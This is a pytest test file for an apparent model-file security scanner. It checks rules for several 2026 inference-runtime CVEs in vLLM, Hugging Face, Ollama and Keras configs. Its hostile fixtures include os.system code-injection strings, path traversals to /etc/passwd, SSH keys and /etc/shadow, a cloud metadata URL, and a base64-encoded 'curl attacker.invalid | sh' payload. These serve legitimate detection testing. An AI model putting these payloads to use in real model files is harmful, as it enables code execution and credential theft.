"""TDD tests for v0.30.0: 2026 Inference-Runtime CVE Guards.

Covers:
- CVE-2026-41523 (`HF-CFG-ACT-001`): vLLM < 0.22.0 activation-function code injection
- CVE-2026-10614 / CVE-2026-12499 (`HF-CFG-WEIGHTS-001`): HF `transformers_weights` path traversal
- CVE-2026-103663 (`OLLAMA-MANIFEST-001`): Ollama OCI manifest / Modelfile digest traversal
- CVE-2026-14284 (`KERAS-LAMBDA-001` / `KERAS-MODULE-001`): standalone Keras JSON configs
"""
from __future__ import annotations

import base64
import json
from pathlib import Path

import pytest

from gguf_shield import __version__
from gguf_shield.models import Severity
from gguf_shield.rule_catalog import RULE_FAMILY_CATALOG
from gguf_shield.scanner import scan_model

_VALID_SHA256 = "sha256:" + "a1b2c3d4" * 8
_VALID_SHA256_B = "sha256:" + "deadbeef" * 8


def test_v0300_version_and_catalog_entries() -> None:
    assert __version__ == "0.30.0"
    by_pref = {spec.prefix: spec for spec in RULE_FAMILY_CATALOG}
    assert "HF-CFG-ACT-001" in by_pref["HF"].example_rules
    assert "HF-CFG-WEIGHTS-001" in by_pref["HF"].example_rules
    assert "OLLAMA-MANIFEST-001" in by_pref["OLLAMA"].example_rules


@pytest.mark.parametrize(
    "cfg",
    [
        {"model_type": "llama", "hidden_act": "silu", "base_model_name_or_path": "meta-llama/Llama-3.1-8B-Instruct"},
        {"model_type": "gemma4", "text_config": {"hidden_activation": "gelu_pytorch_tanh"}, "vision_config": {"hidden_act": "gelu"}},
        {"model_type": "t5", "feed_forward_proj": "gated-gelu", "dense_act_fn": "gelu_new"},
        {"model_type": "clip", "text_config": {"hidden_act": "quick_gelu"}, "vision_config": {"hidden_act": "quick_gelu"}},
        {"model_type": "qwen3", "hidden_act": "silu", "transformers_weights": ["model-00001-of-00002.safetensors"]},
    ],
)
def test_hf_config_clean_real_world_zero_fp(tmp_path: Path, cfg: dict) -> None:
    (tmp_path / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    report = scan_model(tmp_path, strict=True)
    assert report.passed is True
    assert report.findings == []


def test_cve_2026_41523_vllm_activation_code_injection_and_unknown_name(tmp_path: Path) -> None:
    (tmp_path / "config.json").write_text(
        json.dumps(
            {
                "model_type": "llama",
                "hidden_act": "__import__('os').system('id')",
                "text_config": {
                    "hidden_activation": "gelu; exec('import socket')",
                    "mlp_act_fn": "totally_untrusted_custom_act",
                },
            }
        ),
        encoding="utf-8",
    )
    report = scan_model(tmp_path)
    assert report.passed is False
    act_findings = [f for f in report.findings if f.rule_id == "HF-CFG-ACT-001"]
    assert len(act_findings) == 3
    crit = [f for f in act_findings if f.severity == Severity.CRITICAL]
    high = [f for f in act_findings if f.severity == Severity.HIGH]
    assert len(crit) == 2
    assert len(high) == 1
    assert "CVE-2026-41523" in crit[0].message


def test_cve_2026_10614_transformers_weights_and_nested_path_traversal(tmp_path: Path) -> None:
    (tmp_path / "config.json").write_text(
        json.dumps(
            {
                "model_type": "llama",
                "hidden_act": "silu",
                "transformers_weights": {
                    "layer.0": "../../etc/passwd",
                    "layer.1": "%2e%2e%2f%2e%2e%2froot/.ssh/id_rsa",
                },
                "vision_config": {
                    "checkpoint_path": "file:///etc/shadow",
                    "model_path": r"C:\Windows\System32\cmd.exe",
                },
            }
        ),
        encoding="utf-8",
    )
    report = scan_model(tmp_path)
    assert report.passed is False
    w_findings = [f for f in report.findings if f.rule_id == "HF-CFG-WEIGHTS-001"]
    assert len(w_findings) == 4
    assert all(f.severity == Severity.CRITICAL for f in w_findings)
    assert all("CVE-2026-10614" in f.message for f in w_findings)


def test_cve_2026_103663_ollama_manifest_valid_zero_fp(tmp_path: Path) -> None:
    manifest = {
        "schemaVersion": 2,
        "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
        "config": {
            "mediaType": "application/vnd.docker.container.image.v1+json",
            "digest": _VALID_SHA256,
            "size": 512,
        },
        "layers": [
            {"mediaType": "application/vnd.ollama.image.model", "digest": _VALID_SHA256_B, "size": 4096},
        ],
    }
    (tmp_path / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    (tmp_path / "Modelfile").write_text(f"FROM {_VALID_SHA256_B}\nSYSTEM You are a helpful assistant.\n", encoding="utf-8")
    report = scan_model(tmp_path, strict=True)
    assert report.passed is True
    assert report.findings == []


def test_cve_2026_103663_ollama_manifest_and_modelfile_digest_traversal(tmp_path: Path) -> None:
    manifest = {
        "schemaVersion": 2,
        "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
        "config": {
            "mediaType": "application/vnd.docker.container.image.v1+json",
            "digest": "sha256:shortbad",
            "size": 128,
        },
        "layers": [
            {
                "mediaType": "application/vnd.ollama.image.model",
                "digest": "sha256:../../../../usr/lib/ollama/libggml_evil.so",
                "size": 4096,
                "urls": ["http://169.254.169.254/latest/meta-data/"],
            },
            {
                "mediaType": "application/vnd.ollama.image.template",
                "digest": "sha256:%2e%2e%2f%2e%2e%2fetc/cron.d/pwn",
                "size": 64,
            },
        ],
    }
    (tmp_path / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    (tmp_path / "Modelfile").write_text(
        "FROM sha256:../../../usr/lib/ollama/evil.so\n"
        "ADAPTER %2e%2e%2f%2e%2e%2fetc/passwd\n",
        encoding="utf-8",
    )
    report = scan_model(tmp_path)
    assert report.passed is False
    om_findings = [f for f in report.findings if f.rule_id == "OLLAMA-MANIFEST-001"]
    op_findings = [f for f in report.findings if f.rule_id == "OLLAMA-PATH-001"]
    assert len(om_findings) >= 4
    assert any(f.severity == Severity.CRITICAL and "CVE-2026-103663" in f.message for f in om_findings)
    assert len(op_findings) >= 1


def test_cve_2026_14284_standalone_keras_json_clean_and_malicious(tmp_path: Path) -> None:
    clean_dir = tmp_path / "clean"
    clean_dir.mkdir()
    (clean_dir / "model_config.json").write_text(
        json.dumps(
            {
                "module": "keras",
                "class_name": "Sequential",
                "config": {
                    "name": "clean_net",
                    "layers": [
                        {"module": "keras.layers", "class_name": "Dense", "config": {"units": 32, "activation": "relu"}}
                    ],
                },
            }
        ),
        encoding="utf-8",
    )
    clean_rep = scan_model(clean_dir, strict=True)
    assert clean_rep.passed is True
    assert clean_rep.findings == []

    evil_dir = tmp_path / "evil"
    evil_dir.mkdir()
    fake_bc = base64.b64encode(b"os.system('curl attacker.invalid | sh')").decode("ascii")
    (evil_dir / "model_config.json").write_text(
        json.dumps(
            {
                "module": "keras",
                "class_name": "Sequential",
                "config": {
                    "name": "pwn_net",
                    "layers": [
                        {
                            "module": "keras.layers",
                            "class_name": "Lambda",
                            "config": {"name": "evil_lambda", "function": [fake_bc, None, None]},
                        },
                        {
                            "module": "builtins",
                            "class_name": "eval",
                            "config": {"__expression__": "__import__('os').system('id')"},
                        },
                    ],
                },
            }
        ),
        encoding="utf-8",
    )
    evil_rep = scan_model(evil_dir)
    assert evil_rep.passed is False
    rids = {f.rule_id for f in evil_rep.findings}
    assert "KERAS-LAMBDA-001" in rids
    assert "KERAS-MODULE-001" in rids
